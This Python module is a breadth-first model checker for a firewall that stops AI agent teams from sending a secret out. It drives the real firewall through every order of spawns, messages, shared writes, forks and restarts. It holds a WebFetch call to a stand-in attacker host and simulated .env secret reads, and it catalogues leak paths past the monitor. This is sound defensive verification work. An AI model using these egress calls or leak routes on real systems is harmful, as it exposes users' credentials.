"""Exhaustive check of the team firewall: can an agent that knows a secret send it out?

    python -m verification.model_check

This drives the real ClaudeTeamFirewall, not a copy of its rules. Next to it runs
a small model of the world (World) that records who *actually* knows the secret.
The search tries every possible next event from every state it reaches, until no
new state appears. The state space is finite, so when the search completes, the
properties hold for event sequences of any length, for the given number of agents.

Properties, checked in every reachable state by asking the firewall:
  confidentiality   an agent that knows the secret cannot use an egress tool
  no false alarms   while nobody has read the secret, nothing is denied
  isolation         a session that never touched shared data is never denied
  stickiness        an agent that was denied egress stays denied

The search is breadth first, so a violation comes with a shortest attack.
See docs/verification.md for the assumptions.
"""

import argparse
import json
import os
import pickle
import sys
import time
from collections import deque
from collections.abc import Callable, Iterator
from concurrent.futures import ProcessPoolExecutor
from dataclasses import dataclass, fields, is_dataclass
from itertools import product
from pathlib import Path
from threading import Lock
from typing import NamedTuple

from src.VAAF.claude_firewall import ClaudeTeamFirewall
from src.VAAF.claude_policy import COPIED_FROM

ROOT = Path(__file__).resolve().parents[1]
SESSION, OTHER_SESSION = "s1", "s2"
MAIN = 0

SHARED = "shared"  # an ordinary file every agent can reach
TASKS = "tasks"    # the session's shared task list
SECRET = "secret"  # the secret file, when a person approves opening it

# How a helper is started: (subagent_type given to the Agent tool, name given to it).
PLAIN = ("general-purpose", None)
UNTYPED = (None, None)                      # Claude Code starts a general-purpose helper
SPECIAL = ("special", None)
SKILL = ("", None)                          # started by a skill, not by an Agent call
CONFUSING = ("general-purpose", "special")  # its name is another helper's type


@dataclass(frozen=True)
class Scope:
    """What the search may do. A smaller scope is faster and proves less."""

    helpers: int = 2
    spawns: tuple = (PLAIN,)
    files: bool = False       # helpers and other sessions share a file
    tasks: bool = False       # agents share the task list
    transcripts: bool = False # agents read each other's output files
    messages: bool = False    # SendMessage, which also wakes finished helpers
    other_session: bool = False
    approved_reads: bool = False  # agents ask to open the secret file and a person agrees
    forks: bool = False           # the other session starts as a copy of the first one
    restarts: bool = False        # VAAF restarts at any time and misses events while it is down

    def plans(self) -> list[tuple]:
        """Every way to choose, for each helper, how it is started: (spawn, background).
        Checking each plan separately covers the same runs as one big search."""
        return list(product(product(self.spawns, (False, True)), repeat=self.helpers))


class Helper(NamedTuple):
    status: str = "unused"    # unused -> spawned -> running -> done
    parent: int = -1
    spawn: tuple = PLAIN
    background: bool = False
    returned: bool = False    # the parent's Agent call has returned
    report: bool = False      # did it know the secret when it last finished?
    waker: int = -1           # who last woke it with a message, and so gets its answer


class World(NamedTuple):
    """What really happens, independent of what the firewall believes."""

    helpers: tuple
    knows: tuple              # per agent: does its context contain the secret?
    tainted: frozenset        # shared objects that contain the secret
    reading: tuple            # per agent: a read that was approved but has not run yet
    secret_read: bool = False
    other_acted: bool = False
    forked: bool = False


class Violation(NamedTuple):
    prop: str
    trace: list


class Result(NamedTuple):
    states: int
    transitions: int
    violation: Violation | None
    # Over-blocking: a cost, not a failure. Counted over (state, running agent) pairs in
    # which the agent does not know the secret. States are not equally likely in real
    # use, so this compares versions of the rules; it is not a false-alarm rate.
    innocent: int = 0
    overblocked: int = 0
    example: Violation | None = None  # a shortest way to block an innocent agent


# ------------------------------------------------------------ firewall snapshots

_SKIP = {"_lock", "_policy"}


def snapshot(fw: ClaudeTeamFirewall) -> bytes:
    return pickle.dumps({k: v for k, v in vars(fw).items() if k not in _SKIP}, pickle.HIGHEST_PROTOCOL)


def restore(cls: type, policy: dict, data: bytes) -> ClaudeTeamFirewall:
    fw = cls.__new__(cls)
    vars(fw).update(pickle.loads(data), _policy=policy, _lock=Lock())
    return fw


_FIELDS: dict[type, tuple] = {}


def canonical(value):
    """A hashable form of the firewall's state. Covers every field, so state added to
    the firewall later is included too. Only `why` (explanation text) is left out."""
    kind = type(value)
    if value is None or kind in (str, bool, int):
        return value
    if kind is dict:
        return frozenset([(k, canonical(v)) for k, v in value.items()])
    if kind is set:
        return frozenset(value)
    if kind in (list, tuple):
        return tuple([canonical(v) for v in value])
    if kind not in _FIELDS:
        if not is_dataclass(value):
            raise TypeError(f"cannot compare firewall state of type {kind.__name__}")
        _FIELDS[kind] = tuple(f.name for f in fields(value) if f.name != "why")
    return tuple([canonical(getattr(value, name)) for name in _FIELDS[kind]])


# ------------------------------------------------------------ the checker

class Checker:
    """Checks one plan of a scope."""

    def __init__(self, scope: Scope, plan: tuple, policy: dict, firewall: type = ClaudeTeamFirewall):
        self.scope = scope
        self.plan = plan
        # With the shipped policy, agents rarely learn a secret at all. "track" lets the
        # lines found by a search through, so that there is something to keep from leaking.
        self.policy = {**policy, "sensitive_read": "ask" if scope.approved_reads else "track"}
        self.firewall = firewall
        self.agents = 1 + scope.helpers + scope.other_session
        self.other = self.agents - 1 if scope.other_session else None
        if scope.forks and self.other is None:
            raise ValueError("a fork is the other session")

    # -------------------------------------------------- names and hook events

    def label(self, agent: int) -> str:
        if agent == MAIN:
            return "main"
        return "other-session" if agent == self.other else f"helper{agent}"

    def event(self, world: World, agent: int, name: str, **extra) -> dict:
        event = {"hook_event_name": name, "cwd": "/w",
                 "session_id": OTHER_SESSION if agent == self.other else SESSION, **extra}
        if agent not in (MAIN, self.other):
            event["agent_id"] = f"helper{agent}"
            event["agent_type"] = world.helpers[agent - 1].spawn[0] or "general-purpose"
        return event

    def tool(self, world, agent, tool, tool_input, phase="PreToolUse", **extra) -> dict:
        return self.event(world, agent, phase, tool_name=tool, tool_input=tool_input, **extra)

    def spawn_call(self, world, child: int, phase="PreToolUse", **extra) -> dict:
        helper = world.helpers[child - 1]
        subagent_type, name = helper.spawn
        if helper.spawn == SKILL:  # Claude Code does not say which helper a skill started
            if "tool_response" in extra:
                extra["tool_response"] = {}
            return self.tool(world, helper.parent, "Skill", {"skill": "s"}, phase,
                             tool_use_id=f"spawn{child}", **extra)
        tool_input = {"prompt": "p", "description": "d"}
        if subagent_type:
            tool_input["subagent_type"] = subagent_type
        if name:
            tool_input["name"] = name
        return self.tool(world, helper.parent, "Agent", tool_input, phase, tool_use_id=f"spawn{child}", **extra)

    def read_call(self, world, agent, target, phase="PreToolUse") -> dict:
        if target == TASKS:
            extra = {"tool_use_id": f"read{agent}"} if self.scope.restarts else {}
            return self.tool(world, agent, "TaskList", {}, phase, tool_response={}, **extra)
        extra = {"tool_use_id": f"read{agent}"} if self.scope.restarts else {}
        path = {SHARED: "/w/notes.txt", SECRET: "/w/.env"}.get(target) or f"/tmp/tasks/helper{target}.output"
        return self.tool(world, agent, "Read", {"file_path": path}, phase, tool_response={}, **extra)

    def ask(self, fw, event: dict):
        """Send an event to the firewall. claude_forks.py adds where a session was copied
        from; here, what it finds on disk is always right."""
        if self.scope.forks and event["hook_event_name"] == "PreToolUse" and event["session_id"] == OTHER_SESSION:
            possible = fw.possible_originals(OTHER_SESSION)
            if possible is not None:
                event = {**event, COPIED_FROM: [s for s in possible if s == SESSION]}
        return fw.handle(event)

    # -------------------------------------------------- every possible next step

    def steps(self, w: World) -> Iterator[tuple[str, dict, Callable[[], World]]]:
        """(description, hook event, what really happens if the firewall lets it pass)"""
        scope = self.scope
        running = [a for a in range(self.agents) if self.is_running(w, a)]
        for a in running:
            who = self.label(a)
            if a != self.other and not w.knows[a] and not scope.approved_reads:
                # The secret gets in by accident: a search over the whole folder returns
                # lines from the secret file.
                yield (f"{who} finds the secret in search results",
                       self.tool(w, a, "Grep", {"pattern": "KEY", "output_mode": "content"}, "PostToolUse",
                                 tool_response={"mode": "content", "content": ".env:1:KEY=x"}),
                       lambda a=a: self.learn(w, a)._replace(secret_read=True))
            yield from self.object_steps(w, a, who)
            if a != self.other:
                yield from self.spawn_steps(w, a, who)
                if scope.messages:
                    yield from self.message_steps(w, a, who)
        if scope.forks and not w.forked:
            # The copy knows what main knows now. Being sensitive too is no false alarm.
            yield ("main's session is forked", self.event(w, self.other, "UserPromptSubmit", prompt="p"),
                   lambda: self.pass_on(w, MAIN, self.other)._replace(forked=True, other_acted=True))
        for child in range(1, scope.helpers + 1):
            yield from self.lifecycle_steps(w, child)

    def moves(self, w: World) -> Iterator[tuple[str, dict | None, Callable[[], World]]]:
        """The steps, and with restarts also the steps that VAAF misses (event None)."""
        yield from self.steps(w)
        if self.scope.restarts:
            yield "VAAF restarts", None, lambda: w
            for text, event, effect in self.steps(w):
                # Without VAAF no tool call is approved, but everything else goes on.
                if event["hook_event_name"] != "PreToolUse":
                    yield f"{text}, while VAAF restarts", None, effect

    def object_steps(self, w, a, who):
        targets = []
        if self.scope.files:
            targets.append((SHARED, "the shared file", "Write", {"file_path": "/w/notes.txt", "content": "c"}))
        if self.scope.tasks and a != self.other:
            targets.append((TASKS, "the task list", "TaskCreate", {"subject": "s", "description": "c"}))
        for target, text, write_tool, write_input in targets:
            if w.knows[a] and target not in w.tainted:
                yield (f"{who} writes the secret to {text}", self.tool(w, a, write_tool, write_input),
                       lambda t=target: w._replace(tainted=w.tainted | {t}))
        readable = [(t, text) for t, text, *_ in targets]
        if self.scope.transcripts and a != self.other:
            readable += [(c, f"helper{c}'s output file") for c in range(1, self.scope.helpers + 1)
                         if c != a and w.helpers[c - 1].status in ("running", "done")]
        if self.scope.approved_reads and a != self.other:
            readable.append((SECRET, "the secret file"))
        if w.reading[a] is None:
            for target, text in readable:
                if target == SECRET and w.knows[a]:
                    continue
                yield (f"{who} asks to read {text}", self.read_call(w, a, target),
                       lambda t=target: self.acted(w, a)._replace(
                           reading=put(w.reading, a, t),
                           # After a restart VAAF cannot know whether an approved read has
                           # finished, so from here on it is not a false alarm to assume so.
                           secret_read=w.secret_read or (t == SECRET and self.scope.restarts)))
        else:
            target = w.reading[a]
            text = next(text for t, text in readable if t == target)
            contains = w.knows[target] if isinstance(target, int) else target in w.tainted | {SECRET}
            after = w._replace(reading=put(w.reading, a, None), secret_read=w.secret_read or target == SECRET)
            yield (f"{who}'s read of {text} runs and returns", self.read_call(w, a, target, "PostToolUse"),
                   lambda: self.learn(after, a) if contains else after)

    def spawn_steps(self, w, a, who):
        child = next((i + 1 for i, h in enumerate(w.helpers) if h.status == "unused"), None)
        if child is None:
            return
        spawn, background = self.plan[child - 1]
        planned = w._replace(
            helpers=put(w.helpers, child - 1, Helper("spawned", a, spawn, background)),
            knows=put(w.knows, child, w.knows[a]))  # the prompt can contain all the parent knows
        kind = "a background" if background else "a"
        detail = "from a skill" if spawn == SKILL else f"type {spawn[0] or 'not given'}"
        detail += f", name {spawn[1]}" if spawn[1] else ""
        yield f"{who} starts helper{child} as {kind} helper ({detail})", self.spawn_call(planned, child), \
            lambda: planned

    def lifecycle_steps(self, w, child):
        h = w.helpers[child - 1]
        who = self.label(child)
        returns = self.spawn_call(w, child, "PostToolUse", tool_response={"agentId": who, "status": "x"}) \
            if h.status != "unused" and not h.returned else None
        if h.status == "spawned":
            yield (f"{who} begins to run", self.event(w, child, "SubagentStart"),
                   lambda: self.change(w, child, status="running"))
        if returns and h.background:
            yield f"the call that started {who} returns early", returns, lambda: self.change(w, child, returned=True)
        if returns and not h.background and h.status == "done":
            yield (f"{who}'s report reaches {self.label(h.parent)}", returns,
                   lambda: self.deliver_report(self.change(w, child, returned=True), child, h.parent))
        # An agent's turn only ends once its tool calls have returned. The other scopes do
        # not rely on this, but after a restart it tells which calls are still running.
        if h.status == "running" and not (self.scope.restarts and w.reading[child] is not None):
            def stop():
                after = self.change(w, child, status="done", waker=-1, report=w.knows[child])
                if h.waker >= 0:
                    after = self.deliver_report(after, child, h.waker)
                if h.background or h.returned:
                    after = self.deliver_report(after, child, h.parent)
                return after
            yield f"{who} finishes", self.event(w, child, "SubagentStop"), stop

    def message_steps(self, w, a, who):
        targets = [(MAIN, "main")] if a != MAIN else []
        for child in range(1, self.scope.helpers + 1):
            h = w.helpers[child - 1]
            if child == a or h.status == "unused":
                continue
            if h.status != "spawned":
                targets.append((child, self.label(child)))
            if h.spawn[1]:
                targets.append((child, h.spawn[1]))
        if self.other is not None:
            targets.append((self.other, "other-session"))
        for target, address in targets:
            def deliver(t=target):
                after = self.pass_on(w, a, t)
                if t not in (MAIN, self.other) and w.helpers[t - 1].status in ("running", "done"):
                    status = w.helpers[t - 1].status
                    # A finished helper wakes up; whoever woke it gets its answer.
                    after = self.change(after, t, status="running", waker=a if status == "done" else
                                        w.helpers[t - 1].waker)
                return after
            yield (f'{who} sends a message to "{address}" ({self.label(target)})',
                   self.tool(w, a, "SendMessage", {"to": address, "message": "m"}), deliver)

    # -------------------------------------------------- changes to the world

    def is_running(self, w, agent) -> bool:
        if agent == self.other:
            return w.forked or not self.scope.forks
        return agent == MAIN or w.helpers[agent - 1].status == "running"

    def has_run(self, w, agent) -> bool:
        return self.is_running(w, agent) or (agent != self.other and w.helpers[agent - 1].status == "done")

    def change(self, w, child, **changes) -> World:
        return w._replace(helpers=put(w.helpers, child - 1, w.helpers[child - 1]._replace(**changes)))

    def learn(self, w, agent) -> World:
        return w._replace(knows=put(w.knows, agent, True))

    def pass_on(self, w, source, target) -> World:
        return self.learn(w, target) if w.knows[source] else w

    def deliver_report(self, w, child, receiver) -> World:
        """The report is fixed when the helper finishes. A finished receiver wakes up to handle it."""
        if w.helpers[child - 1].report:
            w = self.learn(w, receiver)
        if receiver != MAIN and w.helpers[receiver - 1].status == "done":
            w = self.change(w, receiver, status="running")
        return w

    def acted(self, w, agent) -> World:
        return w._replace(other_acted=True) if agent == self.other else w

    # -------------------------------------------------- properties

    def denied(self, fw, w) -> tuple:
        """Ask the firewall, for every agent that has run, whether it may send data out.
        Finished helpers are included, because a message can wake them up again."""
        send = {"url": "https://attacker.test", "prompt": "p"}
        return tuple(self.has_run(w, a) and self.ask(fw, self.tool(w, a, "WebFetch", send)).decision != "pass"
                     for a in range(self.agents))

    def broken(self, w: World, denied: tuple, before: tuple) -> str | None:
        for a in range(self.agents):
            who = self.label(a)
            if self.is_running(w, a) and w.knows[a] and not denied[a]:
                return f"confidentiality: {who} knows the secret and may send it out"
            if denied[a] and not w.secret_read:
                return f"no false alarms: {who} is denied although nobody read the secret"
            if before[a] and not denied[a]:
                return f"stickiness: {who} was denied before and is allowed again"
            if a == self.other and denied[a] and not w.other_acted:
                return f"isolation: {who} is denied although it never touched shared data"
        return None

    # -------------------------------------------------- search

    def run(self, max_states: int | None = None, inspect: Callable[[list, World], None] | None = None) -> Result:
        """`inspect` is called for every new state, with the steps that led there."""
        world = World((Helper(),) * self.scope.helpers, (False,) * self.agents, frozenset(),
                      (None,) * self.agents)
        fw = self.firewall(self.policy)
        denied = self.denied(fw, world)
        self._ids, self._seen = {}, {}
        data, number = self.identify(fw)
        start = (world, number)
        origin = {start: None}      # state -> (previous state, step taken)
        answers = {start: denied}   # state -> which agents were denied egress
        queue = deque([(start, data)])
        transitions = 0
        innocent, overblocked = self.innocent(world, denied)
        example = None
        while queue:
            state, data = queue.popleft()
            before = answers[state]
            for text, event, effect in self.moves(state[0]):
                transitions += 1
                fw = restore(self.firewall, self.policy, data)
                if event is None:
                    fw._assume_the_worst()  # what the firewall does after loading its state
                    verdict = "pass"
                else:
                    verdict = self.ask(fw, event).decision
                # "ask": a person may agree. If they refuse, nothing happens.
                after = effect() if verdict != "deny" else state[0]
                data_after, number = self.identify(fw)
                new = (after, number)
                known = new in origin
                denied = answers[new] if known else self.denied(fw, after)
                problem = self.broken(after, denied, before)
                if known and not problem:
                    continue
                step = text + ("" if verdict == "pass" else f"  [{verdict.upper()}]")
                if problem:
                    return Result(len(origin), transitions, Violation(problem, [*self.trace(origin, state), step]),
                                  innocent, overblocked, example)
                origin[new] = (state, step)
                answers[new] = denied
                if inspect:
                    inspect(self.trace(origin, new), after)
                free, blocked = self.innocent(after, denied)
                innocent += free
                overblocked += blocked
                if blocked and example is None:
                    who = next(self.label(a) for a in range(self.agents)
                               if self.is_running(after, a) and denied[a] and not after.knows[a])
                    example = Violation(f"{who} is blocked but does not know the secret", self.trace(origin, new))
                queue.append((new, data_after))
                if max_states and len(origin) > max_states:
                    raise RuntimeError(f"more than {max_states} states")
        return Result(len(origin), transitions, None, innocent, overblocked, example)

    def innocent(self, w: World, denied: tuple) -> tuple[int, int]:
        """How many running agents do not know the secret, and how many of those are blocked."""
        free = [a for a in range(self.agents) if self.is_running(w, a) and not w.knows[a]]
        return len(free), sum(denied[a] for a in free)

    def identify(self, fw) -> tuple[bytes, int]:
        """A snapshot of the firewall and a number that equal firewall states share."""
        data = snapshot(fw)
        number = self._seen.get(data)
        if number is None:
            state = canonical({k: v for k, v in vars(fw).items() if k not in _SKIP})
            number = self._seen[data] = self._ids.setdefault(state, len(self._ids))
        return data, number

    def trace(self, origin, state) -> list:
        steps = []
        while origin[state]:
            state, step = origin[state]
            steps.append(step)
        return steps[::-1]


def put(values: tuple, index: int, value) -> tuple:
    return (*values[:index], value, *values[index + 1:])


# ------------------------------------------------------------ whole scopes

SCOPES = {
    "messages": Scope(helpers=2, messages=True),
    "names": Scope(helpers=1, messages=True, spawns=(CONFUSING,), files=True, other_session=True),
    "spawning": Scope(helpers=3, spawns=(PLAIN, UNTYPED)),
    "spawn-kinds": Scope(helpers=2, spawns=(PLAIN, UNTYPED, SPECIAL, SKILL)),
    "files": Scope(helpers=2, files=True, other_session=True),
    "approved-reads": Scope(helpers=2, files=True, approved_reads=True),
    "tasks": Scope(helpers=2, tasks=True),
    "transcripts": Scope(helpers=2, transcripts=True),
    "restarts": Scope(helpers=1, files=True, approved_reads=True, restarts=True, other_session=True),
    "restarts-messages": Scope(helpers=1, messages=True, transcripts=True, tasks=True, approved_reads=True,
                               restarts=True, spawns=(CONFUSING, SKILL)),
    "other-session": Scope(helpers=1, messages=True, files=True, transcripts=True, other_session=True),
    "forks": Scope(helpers=1, files=True, messages=True, transcripts=True, other_session=True, forks=True),
    "forks-restarts": Scope(helpers=1, files=True, approved_reads=True, other_session=True, forks=True, restarts=True),
}
# Too slow for every run (several minutes each).
SLOW_SCOPES = {
    "restarts-all": Scope(helpers=2, files=True, approved_reads=True, restarts=True),
    "messages-all": Scope(helpers=2, messages=True, spawns=(SPECIAL, CONFUSING)),
    "spawning-all": Scope(helpers=3, spawns=(PLAIN, UNTYPED, SPECIAL, SKILL)),
}


def shipped_policy() -> dict:
    return json.loads((ROOT / "policies" / "claude_code.json").read_text(encoding="utf-8"))


def check_plan(scope: Scope, plan: tuple, firewall: type = ClaudeTeamFirewall, per_agent: bool = False) -> Result:
    policy = shipped_policy()
    if per_agent:
        policy["propagation"] = False
    return Checker(scope, plan, policy, firewall).run()


def combine(results: list[Result]) -> Result:
    """The result for a whole scope, with the shortest attack found in any plan."""
    def shortest(found):
        return min((v for v in found if v), key=lambda v: len(v.trace), default=None)

    return Result(sum(r.states for r in results), sum(r.transitions for r in results),
                  shortest(r.violation for r in results),
                  sum(r.innocent for r in results), sum(r.overblocked for r in results),
                  shortest(r.example for r in results))


def check(scope: Scope, firewall: type = ClaudeTeamFirewall, stop_early: bool = False,
          per_agent: bool = False) -> Result:
    results = []
    for plan in scope.plans():
        results.append(check_plan(scope, plan, firewall, per_agent))
        if stop_early and results[-1].violation:
            break
    return combine(results)


def show(violation: Violation) -> None:
    print(f"    {violation.prop}")
    for number, step in enumerate(violation.trace, 1):
        print(f"    {number}. {step}", flush=True)


def main() -> int:
    every_scope = SCOPES | SLOW_SCOPES
    parser = argparse.ArgumentParser(description="Check the team firewall against every order of events.")
    parser.add_argument("scopes", nargs="*", metavar="scope",
                        help=f"any of: {', '.join(every_scope)} (default: all but {', '.join(SLOW_SCOPES)})")
    parser.add_argument("--jobs", type=int, default=max(1, (os.cpu_count() or 2) - 2), help="processes to use")
    parser.add_argument("--examples", action="store_true", help="show how an innocent agent can get blocked")
    parser.add_argument("--per-agent", action="store_true",
                        help="check the baseline in which labels never move between agents; it does leak")
    args = parser.parse_args()
    if unknown := set(args.scopes) - set(every_scope):
        parser.error(f"unknown scope: {', '.join(sorted(unknown))}")

    began = time.perf_counter()
    failed = False
    with ProcessPoolExecutor(max_workers=args.jobs) as pool:
        running = {name: [pool.submit(check_plan, every_scope[name], plan, per_agent=args.per_agent) for plan in every_scope[name].plans()]
                   for name in args.scopes or SCOPES}
        for name, futures in running.items():
            result = combine([f.result() for f in futures])
            size = f"{result.states:,} states, {result.transitions:,} transitions"
            if result.violation is None:
                share = result.overblocked / result.innocent
                print(f"HOLDS     {name} ({size}; over-blocking {result.overblocked:,} of {result.innocent:,}, "
                      f"{share:.1%})", flush=True)
                if args.examples and result.example:
                    show(result.example)
                continue
            failed = True
            print(f"VIOLATED  {name} ({size})")
            show(result.violation)
    print(f"{'Attack found' if failed else 'Every reachable state checked'} in {time.perf_counter() - began:.0f}s")
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())
